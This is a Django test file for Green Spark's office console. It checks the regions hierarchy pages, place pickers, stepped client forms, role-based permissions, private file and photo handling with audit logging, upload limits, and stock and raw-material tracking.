"""
The office side of the console as Green Spark asked for it in December:
one Regions page, forms that pick places from the database, long forms one
step at a time, and roles an administrator makes -- Office admin, Field
officer and Validator to start with.
"""

from __future__ import annotations

import io
import shutil
import tempfile

from django.contrib.auth import get_user_model
from django.contrib.auth.models import Group
from django.core.files.base import ContentFile
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import TestCase, override_settings
from django.urls import reverse

from apps.operations.models import Client as Household
from apps.operations.models import (
    ClientImage, District, Division, Product, RawMaterial, RawMaterialDelivery,
    RawMaterialDeliveryItem, Region, Sale, SaleImage, Survey, SurveyImage, Union, Upazila,
    Village,
)

from . import roles
from .forms import RegionForm
from .models import Role
from .registry import registry
from .tests import make_user

User = get_user_model()


def jpeg(width=1200, height=800) -> bytes:
    from PIL import Image

    out = io.BytesIO()
    Image.new("RGB", (width, height), (21, 122, 63)).save(out, "JPEG")
    return out.getvalue()


def photo_rows(prefix: str, *files) -> dict:
    """The rows a page sends with one upload in each."""
    data = {
        f"{prefix}-TOTAL_FORMS": str(len(files)), f"{prefix}-INITIAL_FORMS": "0",
        f"{prefix}-MIN_NUM_FORMS": "0", f"{prefix}-MAX_NUM_FORMS": "3",
    }
    for number, upload in enumerate(files):
        data.update({
            f"{prefix}-{number}-image": upload, f"{prefix}-{number}-caption": "",
            f"{prefix}-{number}-sort_order": str(number + 1),
        })
    return data


def no_rows(prefix: str) -> dict:
    """The management form a page sends for a list of rows left empty."""
    return {
        f"{prefix}-TOTAL_FORMS": "0", f"{prefix}-INITIAL_FORMS": "0",
        f"{prefix}-MIN_NUM_FORMS": "0", f"{prefix}-MAX_NUM_FORMS": "3",
    }


def holder_of(role_name: str, username: str):
    """A staff account holding one of the roles made in the console."""
    user = make_user(username, rank=roles.VIEWER)
    user.groups.add(Role.objects.get(name=role_name).group)
    return user


class RegionsPageTests(TestCase):
    """Divisions, districts, upazilas and regions on one page."""

    @classmethod
    def setUpTestData(cls):
        cls.admin = make_user("regions-admin", rank=roles.ADMINISTRATOR)
        cls.rajshahi = Division.objects.create(name="Rajshahi")
        cls.dhaka = Division.objects.create(name="Dhaka")
        cls.bogura = District.objects.create(name="Bogura", division=cls.rajshahi)
        cls.shajahanpur = Upazila.objects.create(
            name="Shajahanpur", district=cls.bogura, division=cls.rajshahi,
        )
        cls.region = Region.objects.create(
            name="Bogura north", division=cls.rajshahi, district=cls.bogura,
            upazila=cls.shajahanpur,
        )
        Household.objects.create(name="A household", region=cls.region)

    def setUp(self):
        self.client.force_login(self.admin)

    def test_everything_is_on_the_one_page_in_its_place(self):
        body = self.client.get(reverse("console:list", args=["regions"])).content.decode()
        for name in ("Rajshahi", "Dhaka", "Bogura", "Shajahanpur", "Bogura north"):
            self.assertIn(name, body)
        self.assertIn("No districts in this division yet.", body)   # Dhaka
        self.assertIn("1 household", body)
        self.assertIn(registry.get("upazilas").edit_url(self.shajahanpur.pk), body)
        self.assertIn(registry.get("divisions").delete_url(self.dhaka.pk), body)

    def test_a_search_keeps_the_places_around_what_it_found(self):
        body = self.client.get(
            reverse("console:list", args=["regions"]), {"q": "north"},
        ).content.decode()
        self.assertIn("Bogura north", body)
        self.assertIn("Rajshahi", body)        # the division it is in
        self.assertNotIn(">Dhaka<", body)

    def test_the_menu_has_regions_and_nothing_under_it(self):
        body = self.client.get(reverse("console:dashboard")).content.decode()
        self.assertIn("Regions list", body)
        self.assertIn("Create Region", body)
        self.assertNotIn("Divisions list", body)
        self.assertNotIn("Create Upazila", body)

    def test_a_district_saved_on_its_own_goes_back_to_regions(self):
        response = self.client.post(
            registry.get("region-districts").edit_url(self.bogura.pk),
            {"name": "Bogura", "division": self.rajshahi.pk},
        )
        self.assertRedirects(response, reverse("console:list", args=["regions"]),
                             fetch_redirect_response=False)


class RegionFormTests(TestCase):
    """Create Region: pick the places it is in, or add them with it."""

    @classmethod
    def setUpTestData(cls):
        cls.rajshahi = Division.objects.create(name="Rajshahi")
        cls.khulna = Division.objects.create(name="Khulna")
        cls.bogura = District.objects.create(name="Bogura", division=cls.rajshahi)

    def test_a_new_division_district_and_upazila_come_with_the_region(self):
        form = RegionForm(data={
            "name": "Satkhira south", "new_division": "Barishal",
            "new_district": "Patuakhali", "new_upazila": "Kalapara",
        })
        self.assertTrue(form.is_valid(), form.errors)
        region = form.save()
        self.assertEqual(region.upazila.name, "Kalapara")
        self.assertEqual(region.district.name, "Patuakhali")
        self.assertEqual(region.division.name, "Barishal")
        self.assertEqual(region.upazila.district, region.district)
        self.assertEqual(region.upazila.division, region.division)

    def test_picking_a_district_files_it_under_that_district_s_division(self):
        form = RegionForm(data={"name": "Bogura west", "district": self.bogura.pk})
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(form.save().division, self.rajshahi)

    def test_a_district_from_another_division_is_refused(self):
        form = RegionForm(data={
            "name": "Mixed", "division": self.khulna.pk, "district": self.bogura.pk,
        })
        self.assertFalse(form.is_valid())
        self.assertIn("district", form.errors)

    def test_a_new_district_needs_a_division(self):
        form = RegionForm(data={"name": "Nowhere", "new_district": "Somewhere"})
        self.assertFalse(form.is_valid())
        self.assertIn("new_district", form.errors)

    def test_typing_a_division_that_exists_reuses_it(self):
        form = RegionForm(data={"name": "Again", "new_division": "rajshahi"})
        self.assertTrue(form.is_valid(), form.errors)
        self.assertEqual(form.save().division, self.rajshahi)
        self.assertEqual(Division.objects.filter(name__iexact="rajshahi").count(), 1)

    def test_each_district_says_which_division_it_belongs_to(self):
        html = str(RegionForm()["district"])
        self.assertIn(f'data-parent="{self.rajshahi.pk}"', html)
        self.assertIn('data-cns-parent="division"', html)


class PickFromTheDatabaseTests(TestCase):
    """A client's upazila is chosen from the ones in the database."""

    @classmethod
    def setUpTestData(cls):
        cls.admin = make_user("pick-admin", rank=roles.ADMINISTRATOR)
        division = Division.objects.create(name="Rajshahi")
        district = District.objects.create(name="Bogura", division=division)
        Upazila.objects.create(name="Shajahanpur", district=district, division=division)

    def setUp(self):
        self.client.force_login(self.admin)

    def test_the_client_form_offers_the_upazilas_by_district(self):
        body = self.client.get(registry.get("clients").create_url()).content.decode()
        self.assertIn('<optgroup label="Bogura">', body)
        self.assertIn('<option value="Shajahanpur">Shajahanpur</option>', body)
        self.assertNotIn("---------", body)
        self.assertIn("Choose…", body)

    def test_an_imported_upazila_not_in_the_list_stays_chosen(self):
        household = Household.objects.create(name="Imported", upazila="Sherpur")
        body = self.client.get(registry.get("clients").edit_url(household.pk)).content.decode()
        self.assertIn('<option value="Sherpur" selected>Sherpur</option>', body)


class SteppedFormTests(TestCase):
    """Long forms go one section at a time; short ones stay on one screen."""

    def setUp(self):
        self.client.force_login(make_user("steps-admin", rank=roles.ADMINISTRATOR))

    def test_the_client_form_is_in_steps(self):
        body = self.client.get(registry.get("clients").create_url()).content.decode()
        self.assertIn("data-cns-steps", body)
        # Nine since the signed form was given a step of its own.
        self.assertIn("Step 1 of 9", body)
        self.assertIn('data-cns-step="Where they live"', body)
        self.assertIn('data-cns-step="Signed form"', body)
        self.assertIn("data-cns-next", body)

    def test_a_region_is_one_screen(self):
        body = self.client.get(registry.get("regions").create_url()).content.decode()
        self.assertNotIn("data-cns-steps", body)
        self.assertIn("Or add a new division", body)


class VillageTests(TestCase):
    """Villages are a list under their union, picked on the client form."""

    @classmethod
    def setUpTestData(cls):
        cls.admin = make_user("village-admin", rank=roles.ADMINISTRATOR)
        division = Division.objects.create(name="Dhaka")
        district = District.objects.create(name="Manikganj", division=division)
        upazila = Upazila.objects.create(name="Ghior", district=district, division=division)
        cls.nali = Union.objects.create(name="Nali", upazila=upazila)
        Village.objects.create(name="Ramdiya Nali", union=cls.nali)
        Village.objects.create(name="Kustia", union=Union.objects.create(name="Paila", upazila=upazila))

    def setUp(self):
        self.client.force_login(self.admin)

    def test_the_regions_page_lists_villages_under_their_union(self):
        body = self.client.get(reverse("console:regions")).content.decode()
        self.assertIn('<span class="cns-tally__n">2</span> villages', body)
        self.assertIn("Ramdiya Nali", body)
        self.assertIn(registry.get("villages").create_url(), body)

    def test_searching_finds_a_village(self):
        body = self.client.get(reverse("console:regions"), {"q": "ramdiya"}).content.decode()
        self.assertIn("Ramdiya Nali", body)
        self.assertNotIn("Kustia", body)

    def test_the_client_form_offers_villages_by_union(self):
        body = self.client.get(registry.get("clients").create_url()).content.decode()
        self.assertIn('data-cns-parent="union"', body)
        self.assertIn('<optgroup label="Nali (Ghior)">', body)
        self.assertIn('<option value="Ramdiya Nali" data-parent="Nali">Ramdiya Nali</option>', body)

    def test_a_village_recorded_before_stays_chosen(self):
        household = Household.objects.create(name="Imported", village="Charigram")
        body = self.client.get(registry.get("clients").edit_url(household.pk)).content.decode()
        self.assertIn('<option value="Charigram" selected>Charigram</option>', body)

    def test_a_village_is_added_under_its_union(self):
        response = self.client.post(
            registry.get("villages").create_url(), {"name": "Baniajuri", "union": self.nali.pk},
        )
        self.assertEqual(response.status_code, 302)
        self.assertEqual(Village.objects.get(name="Baniajuri").union, self.nali)


class RoleTests(TestCase):
    """The three roles Green Spark asked for, and the means to make more."""

    def test_the_roles_are_ready(self):
        self.assertEqual(
            set(Role.objects.values_list("name", flat=True)),
            {"Office admin", "Manager", "Supervisor", "Field officer", "Validator"},
        )

    def test_a_manager_runs_everything_but_accounts_and_roles(self):
        self.client.force_login(holder_of("Manager", "a-manager"))
        for slug in ("clients", "sales", "products", "villages", "posts", "events"):
            self.assertEqual(self.client.get(registry.get(slug).url()).status_code, 200, slug)
        self.assertEqual(self.client.get(registry.get("staff").url()).status_code, 403)
        self.assertEqual(self.client.get(registry.get("roles").url()).status_code, 403)

    def test_a_supervisor_looks_after_the_field_work(self):
        supervisor = holder_of("Supervisor", "a-supervisor")
        self.client.force_login(supervisor)
        for slug in ("clients", "surveys", "sales", "villages"):
            self.assertTrue(registry.get(slug).may_delete(supervisor), slug)
        self.assertEqual(self.client.get(registry.get("products").url()).status_code, 403)
        self.assertEqual(self.client.get(registry.get("posts").url()).status_code, 403)

    def test_each_role_has_its_own_staff_list(self):
        self.client.force_login(make_user("lists-admin", rank=roles.ADMINISTRATOR))
        holder_of("Supervisor", "listed-supervisor")
        holder_of("Manager", "listed-manager")
        supervisor = Role.objects.get(name="Supervisor")
        body = self.client.get(registry.get("staff").url()).content.decode()
        self.assertIn("Manager list", body)
        self.assertIn(f"?role={supervisor.group_id}", body)
        body = self.client.get(registry.get("staff").url(), {"role": supervisor.group_id}).content.decode()
        self.assertIn("listed-supervisor", body)
        self.assertNotIn("listed-manager", body)

    def test_office_admin_can_do_what_the_super_admin_can(self):
        user = holder_of("Office admin", "office-admin")
        self.assertEqual(roles.rank_of(user), roles.ADMINISTRATOR)
        self.assertEqual(roles.label_of(user), "Office admin")
        self.client.force_login(user)
        self.assertEqual(self.client.get(registry.get("roles").url()).status_code, 200)
        self.assertEqual(self.client.get(registry.get("staff").url()).status_code, 200)

    def test_a_field_officer_creates_clients_and_cannot_change_them(self):
        officer = holder_of("Field officer", "field-officer")
        self.client.force_login(officer)
        clients = registry.get("clients")

        response = self.client.post(
            clients.create_url(), {"name": "New household", "status": "created", **no_rows("clientimage")},
        )
        self.assertEqual(response.status_code, 302)
        household = Household.objects.get(name="New household")

        # Opening it gives the record to read, not the form.
        response = self.client.get(clients.edit_url(household.pk))
        self.assertRedirects(response, clients.view_url(household.pk), fetch_redirect_response=False)
        response = self.client.post(clients.edit_url(household.pk), {"name": "Changed"})
        household.refresh_from_db()
        self.assertEqual(household.name, "New household")
        self.assertEqual(self.client.get(clients.delete_url(household.pk)).status_code, 403)

    def test_a_field_officer_sees_surveys_and_clients_only(self):
        self.client.force_login(holder_of("Field officer", "field-officer-2"))
        body = self.client.get(reverse("console:dashboard")).content.decode()
        self.assertIn("Clients list", body)
        self.assertIn("Create Survey", body)
        self.assertNotIn("Sales list", body)
        self.assertNotIn("Home page", body)
        self.assertEqual(self.client.get(registry.get("sales").url()).status_code, 403)
        self.assertEqual(self.client.get(registry.get("projects").url()).status_code, 403)

    def test_a_validator_opens_on_the_validator_panel_and_reads_only(self):
        Survey.objects.create(name="Surveyed household")
        household = Household.objects.create(name="Checked household")
        validator = holder_of("Validator", "verifier")
        self.client.force_login(validator)

        body = self.client.get(reverse("console:dashboard")).content.decode()
        self.assertIn("Validator panel", body)
        self.assertIn("Records to check", body)
        self.assertIn(registry.get("clients").export_url(), body)
        self.assertNotIn("Pending work", body)

        clients = registry.get("clients")
        self.assertEqual(self.client.get(clients.view_url(household.pk)).status_code, 200)
        self.assertEqual(self.client.get(clients.create_url()).status_code, 403)
        self.assertEqual(self.client.get(clients.export_url()).status_code, 200)
        self.assertEqual(self.client.get(registry.get("enquiries").url()).status_code, 403)

    def test_an_administrator_makes_a_role_screen_by_screen(self):
        self.client.force_login(make_user("role-maker", rank=roles.ADMINISTRATOR))
        response = self.client.post(registry.get("roles").create_url(), {
            "name": "Stock keeper",
            "description": "Keeps the stove count right.",
            "can__products": ["view", "edit"],
            "can__sales": ["view"],
        })
        self.assertEqual(response.status_code, 302)
        role = Role.objects.get(name="Stock keeper")
        self.assertEqual(role.permissions, {"products": ["view", "edit"], "sales": ["view"]})
        self.assertTrue(Group.objects.filter(name="Stock keeper").exists())

        keeper = holder_of("Stock keeper", "keeper")
        products = registry.get("products")
        self.assertTrue(products.may_edit(keeper))
        self.assertFalse(products.may_create(keeper))
        self.assertFalse(registry.get("clients").may_view(keeper))

    def test_a_role_cannot_take_a_built_in_rank_s_name(self):
        self.client.force_login(make_user("role-maker-2", rank=roles.ADMINISTRATOR))
        response = self.client.post(registry.get("roles").create_url(), {"name": "Editors"})
        self.assertEqual(response.status_code, 400)

    def test_nobody_below_an_administrator_sees_roles(self):
        self.client.force_login(make_user("publisher", rank=roles.PUBLISHER))
        self.assertEqual(self.client.get(registry.get("roles").url()).status_code, 403)

    def test_the_staff_form_gives_an_account_a_role(self):
        self.client.force_login(make_user("staff-admin", rank=roles.ADMINISTRATOR))
        editor = make_user("becomes-officer", rank=roles.EDITOR)
        officer = Role.objects.get(name="Field officer")
        response = self.client.post(registry.get("staff").edit_url(editor.pk), {
            "username": "becomes-officer", "email": "o@example.test",
            "first_name": "", "last_name": "",
            "role": f"role-{officer.pk}", "is_active": "on",
        })
        self.assertEqual(response.status_code, 302)
        editor = User.objects.get(pk=editor.pk)
        self.assertEqual(
            set(editor.groups.values_list("name", flat=True)), {"Field officer"},
        )
        self.assertEqual(roles.label_of(editor), "Field officer")

    def test_messages_are_website_control(self):
        self.assertEqual(registry.category_of("Messages"), registry.WEBSITE_CONTROL)


class RecordFilesTests(TestCase):
    """
    A survey's signed form and photographs are private: the form that edits
    it must still open, and the record shows them with a link that hands
    them over and logs it.
    """

    def setUp(self):
        self.private = tempfile.mkdtemp(prefix="gssl-private-")
        self.addCleanup(shutil.rmtree, self.private, True)
        self.settings = override_settings(PRIVATE_ROOT=self.private)
        self.settings.enable()
        self.addCleanup(self.settings.disable)
        self.client.force_login(make_user("files-admin", rank=roles.ADMINISTRATOR))
        self.survey = Survey.objects.create(name="Rahima Begum")
        self.survey.pdf_file.save("form.pdf", ContentFile(b"%PDF-1.4 signed"))
        self.photo = SurveyImage(survey=self.survey)
        self.photo.image.save("kitchen.jpg", ContentFile(b"a photograph"))

    def test_a_survey_with_private_files_opens_for_editing(self):
        response = self.client.get(registry.get("surveys").edit_url(self.survey.pk))
        self.assertEqual(response.status_code, 200)
        self.assertIn("form.pdf", response.content.decode())

    def test_the_record_lists_its_photographs(self):
        body = self.client.get(registry.get("surveys").view_url(self.survey.pk)).content.decode()
        self.assertIn("kitchen", body)
        self.assertIn(
            reverse("console:row_file", args=["surveys", self.survey.pk, self.photo.pk]), body,
        )

    def test_a_photograph_is_handed_over_and_logged(self):
        from .models import AuditEntry

        url = reverse("console:row_file", args=["surveys", self.survey.pk, self.photo.pk])
        response = self.client.get(url)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(b"".join(response.streaming_content), b"a photograph")
        self.assertTrue(
            AuditEntry.objects.filter(action="download", object_id=str(self.survey.pk)).exists()
        )

    def test_a_photograph_of_another_survey_is_not_found(self):
        other = Survey.objects.create(name="Someone else")
        url = reverse("console:row_file", args=["surveys", other.pk, self.photo.pk])
        self.assertEqual(self.client.get(url).status_code, 404)


class UploadTests(TestCase):
    """
    A client's and a sale's signed form and up to three photographs, sent
    with the form, as the old panel's upload buttons took them.
    """

    def setUp(self):
        self.private = tempfile.mkdtemp(prefix="gssl-private-")
        self.addCleanup(shutil.rmtree, self.private, True)
        self.settings = override_settings(PRIVATE_ROOT=self.private)
        self.settings.enable()
        self.addCleanup(self.settings.disable)
        self.client.force_login(make_user("upload-admin", rank=roles.ADMINISTRATOR))

    def photo(self, name="kitchen.jpg"):
        return SimpleUploadedFile(name, jpeg(), content_type="image/jpeg")

    def add_client(self, *photos, **extra):
        return self.client.post(registry.get("clients").create_url(), {
            "name": "Uploaded household", "status": "created",
            **photo_rows("clientimage", *photos), **extra,
        })

    def test_a_client_comes_with_a_signed_form_and_photographs(self):
        form = SimpleUploadedFile("form.pdf", b"%PDF-1.4 signed", content_type="application/pdf")
        response = self.add_client(self.photo("one.jpg"), self.photo("two.jpg"), pdf_file=form)
        self.assertEqual(response.status_code, 302)
        household = Household.objects.get(name="Uploaded household")
        self.assertTrue(household.pdf_file.name.endswith(".pdf"))
        self.assertEqual(ClientImage.objects.filter(client=household).count(), 2)

    def test_a_fourth_photograph_is_refused_and_nothing_is_saved(self):
        response = self.add_client(*(self.photo(f"{n}.jpg") for n in range(4)))
        self.assertEqual(response.status_code, 400)
        self.assertFalse(Household.objects.filter(name="Uploaded household").exists())
        self.assertFalse(ClientImage.objects.exists())

    def test_a_photograph_that_is_not_one_is_refused_and_nothing_is_saved(self):
        notes = SimpleUploadedFile("notes.txt", b"not a picture", content_type="text/plain")
        response = self.add_client(notes)
        self.assertEqual(response.status_code, 400)
        self.assertIn("A photograph has to be one of", response.content.decode())
        self.assertFalse(Household.objects.filter(name="Uploaded household").exists())

    def test_a_signed_form_must_be_a_pdf_or_a_picture(self):
        script = SimpleUploadedFile("form.exe", b"MZ", content_type="application/octet-stream")
        response = self.add_client(pdf_file=script)
        self.assertEqual(response.status_code, 400)
        self.assertFalse(Household.objects.filter(name="Uploaded household").exists())

    def test_a_sale_refused_for_its_photograph_takes_no_stock(self):
        stove = Product.objects.create(title="Green ICS double", quantity=10)
        notes = SimpleUploadedFile("notes.txt", b"not a picture", content_type="text/plain")
        response = self.client.post(registry.get("sales").create_url(), {
            "client": "", "product": stove.pk, "region": "", "quantity": 2, "price": "",
            "sold_on": "", "status": "created", "notes": "", **photo_rows("saleimage", notes),
        })
        self.assertEqual(response.status_code, 400)
        self.assertFalse(Sale.objects.exists())
        self.assertEqual(Product.objects.get(pk=stove.pk).quantity, 10)

    def test_the_form_offers_three_photographs_and_upload_boxes(self):
        body = self.client.get(registry.get("sales").create_url()).content.decode()
        self.assertIn('name="saleimage-MAX_NUM_FORMS" value="3"', body)
        self.assertIn("data-cns-drop", body)
        self.assertIn("Click to upload", body)

    def test_large_photographs_are_made_smaller_on_the_phone(self):
        body = self.client.get(registry.get("clients").create_url()).content.decode()
        self.assertRegex(body, r'name="clientimage-0-image"[^>]*data-cns-shrink="1600"'
                               r'|data-cns-shrink="1600"[^>]*name="clientimage-0-image"')
        self.assertRegex(body, r'name="pdf_file"[^>]*data-cns-shrink="2400"'
                               r'|data-cns-shrink="2400"[^>]*name="pdf_file"')


class PhotoTests(TestCase):
    """The small copy of a photograph a record's page, form and map pins show."""

    def setUp(self):
        self.private = tempfile.mkdtemp(prefix="gssl-private-")
        self.addCleanup(shutil.rmtree, self.private, True)
        self.settings = override_settings(PRIVATE_ROOT=self.private)
        self.settings.enable()
        self.addCleanup(self.settings.disable)
        self.client.force_login(make_user("photo-admin", rank=roles.ADMINISTRATOR))
        self.survey = Survey.objects.create(name="Photo survey")
        self.survey.pdf_file.save("form.pdf", ContentFile(b"%PDF-1.4 signed"))
        self.picture = SurveyImage(survey=self.survey)
        self.picture.image.save("kitchen.jpg", ContentFile(jpeg(3000, 2000)))

    def test_a_photograph_comes_back_small_and_is_not_logged(self):
        from PIL import Image

        from .models import AuditEntry

        url = reverse("console:row_photo", args=["surveys", self.survey.pk, self.picture.pk])
        response = self.client.get(url)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response["Content-Type"], "image/jpeg")
        self.assertEqual(Image.open(io.BytesIO(response.content)).size, (640, 427))
        self.assertFalse(AuditEntry.objects.filter(action="download").exists())

    def test_the_record_shows_it_beside_its_download(self):
        body = self.client.get(registry.get("surveys").view_url(self.survey.pk)).content.decode()
        self.assertIn(
            reverse("console:row_photo", args=["surveys", self.survey.pk, self.picture.pk]), body,
        )

    def test_a_pdf_has_no_photograph(self):
        url = reverse("console:photo", args=["surveys", self.survey.pk, "pdf_file"])
        self.assertEqual(self.client.get(url).status_code, 404)

    def test_only_a_file_field_is_offered(self):
        url = reverse("console:photo", args=["surveys", self.survey.pk, "name"])
        self.assertEqual(self.client.get(url).status_code, 404)

    def test_someone_who_may_not_read_sales_sees_none_of_their_photographs(self):
        sale = Sale.objects.create()
        picture = SaleImage(sale=sale)
        picture.image.save("stove.jpg", ContentFile(jpeg()))
        self.client.force_login(holder_of("Field officer", "photo-officer"))
        url = reverse("console:row_photo", args=["sales", sale.pk, picture.pk])
        self.assertEqual(self.client.get(url).status_code, 403)


class RelatedRecordsTests(TestCase):
    """A client's record lists the surveys and sales that point at it."""

    def test_a_client_shows_their_surveys_and_sales(self):
        self.client.force_login(make_user("related-admin", rank=roles.ADMINISTRATOR))
        household = Household.objects.create(name="Karim household")
        Survey.objects.create(name="Karim survey", client=household)
        Sale.objects.create(client=household)
        body = self.client.get(registry.get("clients").view_url(household.pk)).content.decode()
        self.assertIn("Karim survey", body)
        self.assertIn("Sales", body)


class UnionTests(TestCase):
    """Unions are a list under their upazila, picked on the client and survey forms."""

    @classmethod
    def setUpTestData(cls):
        cls.admin = make_user("union-admin", rank=roles.ADMINISTRATOR)
        division = Division.objects.create(name="Dhaka")
        district = District.objects.create(name="Manikganj", division=division)
        cls.sadar = Upazila.objects.create(name="Manikganj Sadar", district=district, division=division)
        cls.saturia = Upazila.objects.create(name="Saturia", district=district, division=division)
        Union.objects.create(name="Jagir", upazila=cls.sadar)
        Union.objects.create(name="Betila-Mitara", upazila=cls.sadar)
        # The same name under two upazilas is allowed, and each keeps its own.
        Union.objects.create(name="Dighi", upazila=cls.sadar)
        Union.objects.create(name="Dighi", upazila=cls.saturia)

    def setUp(self):
        self.client.force_login(self.admin)

    def test_the_regions_page_lists_unions_under_their_upazila(self):
        body = self.client.get(reverse("console:regions")).content.decode()
        self.assertIn('<span class="cns-tally__n">4</span> unions', body)
        self.assertIn("Betila-Mitara", body)
        self.assertIn(registry.get("unions").create_url(), body)

    def test_searching_finds_a_union(self):
        body = self.client.get(reverse("console:regions"), {"q": "jagir"}).content.decode()
        self.assertIn("Jagir", body)
        self.assertIn("Manikganj Sadar", body)
        self.assertNotIn("Betila-Mitara", body)

    def test_the_client_form_offers_unions_by_upazila(self):
        body = self.client.get(registry.get("clients").create_url()).content.decode()
        self.assertIn('data-cns-parent="upazila"', body)
        self.assertIn('<optgroup label="Manikganj Sadar (Manikganj)">', body)
        self.assertIn('<option value="Jagir" data-parent="Manikganj Sadar">Jagir</option>', body)
        self.assertIn('<option value="Dighi" data-parent="Saturia">Dighi</option>', body)

    def test_a_union_recorded_before_stays_chosen(self):
        household = Household.objects.create(name="Imported", union="Putail")
        body = self.client.get(registry.get("clients").edit_url(household.pk)).content.decode()
        self.assertIn('<option value="Putail" selected>Putail</option>', body)

    def test_a_chosen_union_is_saved_as_its_name(self):
        survey = Survey.objects.create(name="A survey")
        response = self.client.get(registry.get("surveys").edit_url(survey.pk))
        self.assertIn("Jagir", response.content.decode())

    def test_the_validator_reads_unions(self):
        self.client.force_login(holder_of("Validator", "union-validator"))
        self.assertEqual(self.client.get(registry.get("unions").url()).status_code, 200)


class StockTests(TestCase):
    """A product's stock follows the sales recorded against it."""

    def setUp(self):
        self.client.force_login(make_user("stock-admin", rank=roles.ADMINISTRATOR))
        self.stove = Product.objects.create(title="Green ICS double", quantity=10)
        self.single = Product.objects.create(title="Green ICS single", quantity=5)

    def stock(self, product=None):
        return Product.objects.get(pk=(product or self.stove).pk).quantity

    def sell(self, quantity=3, status="created", product=None, sale=None):
        module = registry.get("sales")
        url = module.edit_url(sale.pk) if sale else module.create_url()
        return self.client.post(url, {
            "client": "", "product": (product or self.stove).pk, "region": "",
            "quantity": quantity, "price": "", "sold_on": "", "status": status, "notes": "",
            **no_rows("saleimage"),
        })

    def test_a_sale_takes_its_quantity_off_the_stock(self):
        self.assertEqual(self.sell(3).status_code, 302)
        self.assertEqual(self.stock(), 7)

    def test_changing_the_quantity_moves_the_difference(self):
        self.sell(3)
        sale = Sale.objects.get()
        self.sell(5, sale=sale)
        self.assertEqual(self.stock(), 5)

    def test_moving_a_sale_to_another_product_moves_the_stock(self):
        self.sell(3)
        self.sell(2, product=self.single, sale=Sale.objects.get())
        self.assertEqual(self.stock(), 10)
        self.assertEqual(self.stock(self.single), 3)

    def test_a_rejected_sale_gives_its_units_back(self):
        self.sell(3)
        self.sell(3, status="rejected", sale=Sale.objects.get())
        self.assertEqual(self.stock(), 10)

    def test_deleting_a_sale_gives_its_units_back_and_restoring_takes_them_again(self):
        from django.core import serializers

        self.sell(4)
        sale = Sale.objects.get()
        data = serializers.serialize("json", [sale])
        sale.delete()
        self.assertEqual(self.stock(), 10)
        for wrapper in serializers.deserialize("json", data):
            wrapper.save()     # what the trash does
        self.assertEqual(self.stock(), 6)

    def test_more_than_is_in_stock_is_refused(self):
        response = self.sell(11)
        self.assertEqual(response.status_code, 400)
        self.assertIn("Only 10 of Green ICS double in stock", response.content.decode())
        self.assertEqual(self.stock(), 10)

    def test_an_imported_sale_leaves_the_stock_alone(self):
        sale = Sale.objects.create(product=self.stove, quantity=4, legacy_id=77)
        sale.quantity = 6
        sale.save()
        sale.delete()
        self.assertEqual(self.stock(), 10)


class RawMaterialTests(TestCase):
    """The parts follow the stoves sold and the deliveries received."""

    def setUp(self):
        self.client.force_login(make_user("parts-admin", rank=roles.ADMINISTRATOR))
        self.double = Product.objects.create(title="Double burner stove", quantity=10)
        self.single = Product.objects.create(title="Single burner stove", quantity=10)
        self.burner = RawMaterial.objects.create(name="Double burner", quantity=20)
        self.burner.products.add(self.double)
        self.chimney = RawMaterial.objects.create(name="Chimney", quantity=50)
        self.chimney.products.add(self.double, self.single)

    def stock(self, part):
        return RawMaterial.objects.get(pk=part.pk).quantity

    def test_a_sale_takes_one_of_each_part_its_stove_uses(self):
        sale = Sale.objects.create(product=self.single, quantity=2)
        self.assertEqual((self.stock(self.burner), self.stock(self.chimney)), (20, 48))
        sale.product = self.double
        sale.save()
        self.assertEqual((self.stock(self.burner), self.stock(self.chimney)), (18, 48))
        sale.delete()
        self.assertEqual((self.stock(self.burner), self.stock(self.chimney)), (20, 50))

    def test_a_delivery_adds_its_parts_and_moves_them_when_changed(self):
        delivery = RawMaterialDelivery.objects.create(received_on="2025-07-15")
        item = RawMaterialDeliveryItem.objects.create(
            delivery=delivery, material=self.burner, quantity=200,
        )
        self.assertEqual(self.stock(self.burner), 220)
        item.quantity = 170
        item.save()
        self.assertEqual(self.stock(self.burner), 190)
        delivery.delete()
        self.assertEqual(self.stock(self.burner), 20)

    def test_an_imported_delivery_leaves_the_stock_alone(self):
        delivery = RawMaterialDelivery.objects.create(received_on="2025-02-01", legacy_id=4)
        RawMaterialDeliveryItem.objects.create(delivery=delivery, material=self.burner, quantity=169)
        delivery.delete()
        self.assertEqual(self.stock(self.burner), 20)

    def test_a_delivery_is_recorded_from_the_console(self):
        response = self.client.post(registry.get("raw-material-deliveries").create_url(), {
            "received_on": "2025-07-15", "product": self.double.pk, "region": "",
            "remarks": "All ok",
            "rawmaterialdeliveryitem-TOTAL_FORMS": "1",
            "rawmaterialdeliveryitem-INITIAL_FORMS": "0",
            "rawmaterialdeliveryitem-MIN_NUM_FORMS": "0",
            "rawmaterialdeliveryitem-MAX_NUM_FORMS": "1000",
            "rawmaterialdeliveryitem-0-material": self.chimney.pk,
            "rawmaterialdeliveryitem-0-quantity": "25",
        })
        self.assertEqual(response.status_code, 302)
        self.assertEqual(self.stock(self.chimney), 75)
        body = self.client.get(registry.get("raw-materials").url()).content.decode()
        self.assertIn("Chimney", body)
        self.assertIn("Double burner stove, Single burner stove", body)

    def test_raw_materials_are_on_the_product_menu(self):
        body = self.client.get(registry.get("products").url()).content.decode()
        self.assertIn("Raw materials list", body)
        self.assertIn("Raw material deliveries list", body)


class FormButtonTests(TestCase):
    """PDF Form, beside Edit and Delete on the client and survey lists."""

    def setUp(self):
        self.private = tempfile.mkdtemp(prefix="gssl-private-")
        self.addCleanup(shutil.rmtree, self.private, True)
        self.settings = override_settings(PRIVATE_ROOT=self.private)
        self.settings.enable()
        self.addCleanup(self.settings.disable)
        self.client.force_login(make_user("form-admin", rank=roles.ADMINISTRATOR))
        self.survey = Survey.objects.create(name="Rahima Begum")
        self.survey.pdf_file.save("form.pdf", ContentFile(b"%PDF-1.4 signed"))
        self.url = reverse("console:file", args=["surveys", self.survey.pk, "pdf_file"])

    def test_the_list_links_each_form_and_greys_out_a_missing_one(self):
        Survey.objects.create(name="No form yet")
        body = self.client.get(registry.get("surveys").url()).content.decode()
        self.assertIn(f'href="{self.url}"', body)
        self.assertEqual(body.count("PDF Form"), 2)
        self.assertIn("No signed form on this record yet", body)
        clients = self.client.get(registry.get("clients").url()).content.decode()
        self.assertNotIn("data-cns-form-link", clients)   # no client has a form yet

